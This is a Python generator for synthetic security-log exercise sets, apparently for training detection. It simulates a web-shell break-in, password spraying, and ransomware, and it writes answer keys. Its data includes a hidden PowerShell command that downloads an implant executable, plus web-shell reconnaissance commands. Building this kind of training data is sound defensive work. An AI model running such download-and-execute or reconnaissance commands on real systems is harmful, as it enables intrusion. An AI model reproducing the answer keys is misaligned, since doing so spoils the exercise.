"""Builds sets 17 to 22: other networks, other background days.   python generate_worlds.py [set_18 ...]"""
import json, os, sys
import worlds
from engine import CUT, HERE, S32, SYS, TICK, Pid, stamp
from generate import MIN, WK, rest
from generate_hard import Crowd
from moves import ADMIN, CMD, PS

W3WP = S32 + "inetsrv\\w3wp.exe"


class World(Crowd):
    def web(self, ip, method, path, status, size, agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0"):
        self.emit("weblog", None, host=self.hn("SRV-WEB"), remote_ip=ip, method=method, path=path, status=status,
                  bytes=size, user_agent=agent, referer="-")

    def web_shell(self, ep):
        """An upload page is abused; commands then run under the web server's own process."""
        src, r = "%d.%d.%d.%d" % tuple(self.r.randint(11, 220) for _ in range(4)), self.r
        app, lid = "IIS APPPOOL\\DefaultAppPool", self.lid()
        self.set("initial access", "T1190", "Web application probed from %s" % src)
        for path, status in (("/login", 200), ("/app/api/import", 404), ("/api/orders", 302), ("/app/api/import", 200)):
            self.web(src, "POST" if "import" in path else "GET", path, status, r.randint(400, 9000)); self.few(4, 90)
        shell = "/static/%s.aspx" % self.word(6)
        w = Pid()
        self.file("SRV-WEB", W3WP, "C:\\inetpub\\wwwroot" + shell.replace("/", "\\"), app, w)
        self.set("persistence", "T1505.003", "Web shell %s used from %s" % (shell, src))
        self.facts["c2"].append(dict(value=src, kind="ip", from_host="SRV-WEB", style="web shell, inbound", since=stamp(self.t)))
        for c in self.r.sample(["whoami /priv", "ipconfig /all", "dir C:\\inetpub", "tasklist /svc", "net localgroup administrators"], 3):
            self.few(10, 110)
            self.web(src, "POST", shell, 200, r.randint(300, 6000))
            self.proc("SRV-WEB", W3WP, CMD, "cmd.exe /c %s" % c, app, lid, w)
        self.few(30, 150)
        self.set("execution", "T1059.001", "The web server's process starts the implant")
        self.web(src, "POST", shell, 200, r.randint(300, 6000))
        p = self.proc("SRV-WEB", W3WP, PS, "powershell -NoLogo -NoProfile -w hidden -Command \"iwr https://%s/%s -OutFile C:\\Windows\\Temp\\%s.exe\"" % (ep[0], self.word(5), "aspnet_state2"), app, lid, w)
        self.fetch("SRV-WEB", PS, app, p, ep, r.randint(200000, 800000))
        img = "C:\\Windows\\Temp\\aspnet_state2.exe"
        self.file("SRV-WEB", PS, img, app, p); self.few(3, 20)
        pid = self.proc("SRV-WEB", W3WP, img, img, SYS, lid, w, own=True)
        f = self.foothold("SRV-WEB", SYS, lid, img, pid, img)
        f.payload = img
        return f

    def spray(self, src, users, account, bad=True):
        """One guess for each user, slowly, from one workstation."""
        self.set(*(("credential access", "T1110.003", "Password spraying from %s" % self.hn(src)) if bad else
                   ("harmless", "", "Mistyped passwords on %s" % self.hn(src))))
        for u in users:
            self.few(6, 70)
            self.emit("security", 4625, host=self.hn("DC01") if bad else self.hn(src), target_user=u, logon_type=3 if bad else 2,
                      ip_address=self.ip(src) if bad else "-", logon_process="NtLmSsp", failure_reason="Unknown user name or bad password")
        if account:
            self.few(10, 60)
            self.emit("security", 4776, host=self.hn("DC01"), target_user=account, workstation=self.hn(src), status="0x0",
                      auth_package="MICROSOFT_AUTHENTICATION_PACKAGE_V1_0")
            self.logon("DC01", account, 3, self.ip(src))
            self.stolen(account, "local_admin", src)


def web_server_break_in(s):
    """Entry through the company's web application, no user involved; ransomware by group policy."""
    s.t = s.r.uniform(15, 35) * MIN
    ep = s.endpoint()
    a = s.web_shell(ep); s.c2(a, ep, "web", (2, 5))
    s.wait(3, 8); s.look(a, 4)
    s.wait(3, 8); s.dump(a, "memory", [("CORP\\svc_appadmin", "local_admin")])
    s.wait(2, 6); s.sweep(a, ["SRV-SQL", "SRV-FILE", "SRV-PRINT", "SRV-MGMT"])
    s.wait(3, 8); b = s.move(a, "SRV-SQL", "CORP\\svc_appadmin", "winrm"); s.c2(b, ep, "web", (3, 6))
    s.wait(3, 8); s.persist(b, "service")
    s.wait(3, 8); s.dump(b, "comsvcs", [(ADMIN, "domain_admin")])
    s.wait(3, 8); c = s.move(b, "DC01", ADMIN, "wmi"); s.c2(c, ep, "web", (3, 7))
    s.wait(3, 8); s.ransom(c, "gpo", rest(s))
    s.close(a, b, c)


def password_spray(s):
    """Phishing, then one password guess per user until a service account opens; files leave the company."""
    s.t = s.r.uniform(15, 35) * MIN
    ep = s.endpoint(False)
    a = s.phish("WKS03", "word", ep); s.c2(a, ep, "ip", (2, 6))
    s.wait(3, 8); s.look(a, 3)
    users = [s.user_of(h) for h in s.r.sample(WK, 17)]
    s.wait(3, 8); s.spray("WKS03", users, "CORP\\svc_mgmtadmin")
    s.wait(3, 8); s.persist(a, "task")
    s.wait(3, 8); b = s.move(a, "SRV-MGMT", "CORP\\svc_mgmtadmin", "winrm"); s.c2(b, ep, "ip", (3, 7))
    s.wait(4, 9); s.dump(b, "tool", [(ADMIN, "domain_admin")])
    s.wait(4, 9); c = s.move(b, "SRV-FILE", ADMIN, "service"); s.c2(c, ep, "ip", (3, 7))
    s.wait(4, 9); s.steal(c, ep)
    s.close(a, b, c)


def quiet_walk(s):
    """Only ordinary shapes, from a workstation to the print server and the file server; no damage yet."""
    s.t = s.r.uniform(20, 40) * MIN
    e1, e2 = s.endpoint(), s.endpoint(False)
    a = s.helper("WKS12", "excel"); s.c2(s.inside_chrome(a), e1, "web", (3, 9)); a.remote = e1[1]
    s.wait(8, 16); s.touch_lsass(a, [(a.user, "user"), (ADMIN, "domain_admin")])
    s.wait(8, 16); b = s.psexec(a, "SRV-PRINT"); s.c2(b, e2, "quiet", (4, 10))
    s.wait(8, 16); s.vendor_task(b, "\\Microsoft\\ContosoLicensingMonitor", "C:\\ProgramData\\Cisco\\Secure Client\\vpnagent.exe")
    s.wait(8, 16); c = s.psexec(b, "SRV-FILE"); s.c2(c, e2, "quiet", (4, 10))
    s.close(a, b, c)
    s.crowd([("WKS07", 40, "Clipnest", "api.clipnest.com"), ("WKS20", 88, "Notecove", "api.notecove.io"), ("WKS02", 135, "PlanPeak", "api.planpeak.io")],
            ("rooms.deskhive.app", ["WKS05", "WKS12", "WKS18", "WKS23"], 20), ("WKS13", 50), [("WKS16", 95), ("WKS13", 160)])


def busy_day_ransom(s):
    """Fake update during working hours, WMI between workstations, ransomware over PsExec."""
    s.t = s.r.uniform(20, 45) * MIN
    ep, e2 = s.endpoint(), s.endpoint()
    a = s.phish("WKS15", "drive-by", ep); s.c2(a, [ep, e2], "web", (2, 5))
    s.wait(2, 6); s.look(a, 4)
    s.wait(2, 6); s.persist(a, "run")
    s.wait(3, 8); s.dump(a, "comsvcs", [(a.user, "user"), ("CORP\\svc_helpdesk", "local_admin")])
    s.wait(3, 8); b = s.move(a, "WKS01", "CORP\\svc_helpdesk", "wmi"); s.c2(b, [e2, ep], "web", (2, 6))
    s.wait(3, 8); s.dump(b, "memory", [(ADMIN, "domain_admin")])
    s.wait(3, 8); c = s.move(b, "SRV-PRINT", ADMIN, "task"); s.c2(c, [ep, e2], "web", (3, 6))
    s.wait(2, 5); s.cover(c)
    s.wait(3, 8); s.ransom(c, "psexec", rest(s, "SRV-PRINT")[:18])
    s.close(a, b, c)


def plain_evening(s):
    """No attacker and nothing added."""


def busy_clean_day(s):
    """No attacker: working hours with a software rollout, new apps, an admin tour and mistyped passwords."""
    s.t = 35 * MIN; s.rollout("WKS16", ["WKS01", "WKS06", "WKS09", "WKS14", "WKS18", "WKS22"])
    for h, at, n in (("WKS04", 22, 3), ("WKS19", 91, 2), ("WKS11", 143, 4)):
        s.t = at * MIN; s.spray(h, [s.user_of(h)] * n, None, bad=False)
    s.crowd([("WKS10", 27, "Tidewrite", "api.tidewrite.app"), ("WKS24", 74, "Clipnest", "api.clipnest.com"), ("WKS17", 120, "Notecove", "api.notecove.io")],
            ("polls.voxbench.co", ["WKS00", "WKS08", "WKS13", "WKS21"], 30), ("WKS13", 65), [("WKS16", 105), ("WKS13", 175)])


SETS = [  # number, plot, seed, background day, hour, title, level, outcome
    (17, web_server_break_in, 17093, "2026-11-07", 0, "Break-in through the web server, ransomware by group policy", "easy", "ransomware"),
    (18, password_spray, 18211, "2026-11-10", 9, "Password spraying during working hours, files sent out", "easy", "data theft"),
    (19, quiet_walk, 19387, "2026-11-09", 4, "Quiet attacker in ordinary shapes, no damage yet", "very hard", "in progress"),
    (20, busy_day_ransom, 20173, "2026-11-06", 13, "Fake update during working hours, ransomware over PsExec", "easy", "ransomware"),
    (21, plain_evening, 21, "2026-11-08", 20, "No attacker: an ordinary evening", "clean", "none"),
    (22, busy_clean_day, 22541, "2026-11-05", 8, "No attacker: busy working hours with new software and IT work", "clean", "none"),
]


def main():
    os.makedirs(worlds.FOLDER, exist_ok=True)
    for n, plot, seed, day, hour, title, level, outcome in SETS:
        name = "set_%02d" % n
        if sys.argv[1:] and name not in sys.argv[1:]:
            continue
        span = worlds.set_background(day, hour, seed)
        s = World(name, seed)
        plot(s)
        s.write(os.path.join(HERE, "sets"), os.path.join(HERE, "answers"), title, level, outcome, plot.__doc__.strip())
        names = worlds.mapping(seed)
        files = [os.path.join(d, f) for d, _, fs in os.walk(os.path.join(HERE, "sets", name)) for f in fs]
        files += [os.path.join(HERE, "answers", name + e) for e in (".json", "_records.csv")]
        for path in files:
            with open(path, encoding="utf-8", newline="") as f:
                text = f.read()
            with open(path, "w", encoding="utf-8", newline="") as f:
                f.write(worlds.rename(text, names))
        with open(os.path.join(worlds.FOLDER, name + ".json"), "w", encoding="utf-8", newline="\n") as f:
            json.dump(dict(span, names=names), f, indent=1)
        bad = sum(x["stage"][0] != "harmless" for x in s.inj)
        print(name, plot.__name__, "background", len(s.w["live"]), "attack", bad, "harmless", len(s.inj) - bad,
              "footholds", [x["host"] for x in s.facts["footholds"]], "encrypted", len(s.facts["encrypted_hosts"]),
              "start", min((x["rec"]["timestamp"][11:16] for x in s.inj if x["stage"][0] != "harmless"), default="-"), "end %.0f min" % (s.t / 60))


if __name__ == "__main__":
    main()
